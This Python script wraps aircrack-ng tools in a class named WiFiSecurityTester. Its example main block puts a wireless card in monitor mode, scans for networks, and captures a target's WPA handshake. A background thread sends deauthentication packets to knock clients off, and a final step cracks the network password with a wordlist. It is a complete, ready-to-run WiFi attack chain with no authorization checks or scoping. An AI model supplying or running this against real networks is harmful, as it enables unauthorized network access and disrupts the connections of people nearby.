import subprocess
import os

class WiFiSecurityTester:
    def __init__(self, interface="wlan0"):
        self.interface = interface
        self.monitor_interface = f"{interface}mon"
    
    def enable_monitor_mode(self):
        """Put wireless card in monitor mode"""
        try:
            result = subprocess.run(
                ["sudo", "airmon-ng", "start", self.interface],
                capture_output=True,
                text=True
            )
            print(result.stdout)
            return result.returncode == 0
        except Exception as e:
            print(f"Error enabling monitor mode: {e}")
            return False
    
    def scan_networks(self, duration=10):
        """Scan for WiFi networks"""
        print(f"Scanning for {duration} seconds...")
        try:
            # This will run for the specified duration
            process = subprocess.Popen(
                ["sudo", "airodump-ng", self.monitor_interface],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )
            
            # Let it run for specified duration
            import time
            time.sleep(duration)
            process.terminate()
            
        except Exception as e:
            print(f"Error scanning: {e}")
    
    def capture_handshake(self, bssid, channel, output_file):
        """Capture 4-way handshake"""
        try:
            cmd = [
                "sudo", "airodump-ng",
                "-c", str(channel),
                "--bssid", bssid,
                "-w", output_file,
                self.monitor_interface
            ]
            
            print(f"Capturing handshake on channel {channel}...")
            print(f"Press Ctrl+C when you see 'WPA handshake' in the output")
            
            subprocess.run(cmd)
            
        except KeyboardInterrupt:
            print("\nCapture stopped")
        except Exception as e:
            print(f"Error capturing: {e}")
    
    def deauth_attack(self, bssid, count=5):
        """Send deauth packets to force reconnection"""
        try:
            result = subprocess.run(
                ["sudo", "aireplay-ng", "-0", str(count), "-a", bssid, self.monitor_interface],
                capture_output=True,
                text=True,
                timeout=30
            )
            print(result.stdout)
            return result.returncode == 0
        except Exception as e:
            print(f"Error during deauth: {e}")
            return False
    
    def crack_password(self, capture_file, wordlist):
        """Attempt to crack the password using wordlist"""
        try:
            print(f"Attempting to crack using wordlist: {wordlist}")
            result = subprocess.run(
                ["sudo", "aircrack-ng", "-w", wordlist, capture_file],
                capture_output=True,
                text=True
            )
            print(result.stdout)
            
            # Check if password was found
            if "KEY FOUND" in result.stdout:
                # Extract password from output
                for line in result.stdout.split('\n'):
                    if "KEY FOUND" in line:
                        print(f"\n✓ {line}")
                return True
            else:
                print("Password not found in wordlist")
                return False
                
        except Exception as e:
            print(f"Error cracking: {e}")
            return False
    
    def disable_monitor_mode(self):
        """Disable monitor mode"""
        try:
            result = subprocess.run(
                ["sudo", "airmon-ng", "stop", self.monitor_interface],
                capture_output=True,
                text=True
            )
            print(result.stdout)
        except Exception as e:
            print(f"Error disabling monitor mode: {e}")


# Example usage
if __name__ == "__main__":
    tester = WiFiSecurityTester(interface="wlan0")
    
    # Step 1: Enable monitor mode
    if tester.enable_monitor_mode():
        print("✓ Monitor mode enabled")
    
    # Step 2: Scan networks (to find BSSID and channel)
    tester.scan_networks(duration=10)
    
    # Step 3: Capture handshake
    # Replace with your actual values
    target_bssid = "AA:BB:CC:DD:EE:FF"
    target_channel = 6
    
    # Run deauth in background while capturing
    import threading
    
    def deauth_loop():
        import time
        time.sleep(5)  # Wait 5 seconds before starting deauth
        for i in range(3):
            print(f"\nSending deauth attempt {i+1}...")
            tester.deauth_attack(target_bssid, count=5)
            time.sleep(10)
    
    # Start deauth in background
    deauth_thread = threading.Thread(target=deauth_loop)
    deauth_thread.daemon = True
    deauth_thread.start()
    
    # Capture handshake (press Ctrl+C when done)
    tester.capture_handshake(target_bssid, target_channel, "capture")
    
    # Step 4: Crack the password
    # tester.crack_password("capture-01.cap", "/path/to/wordlist.txt")
    
    # Step 5: Cleanup
    # tester.disable_monitor_mode()
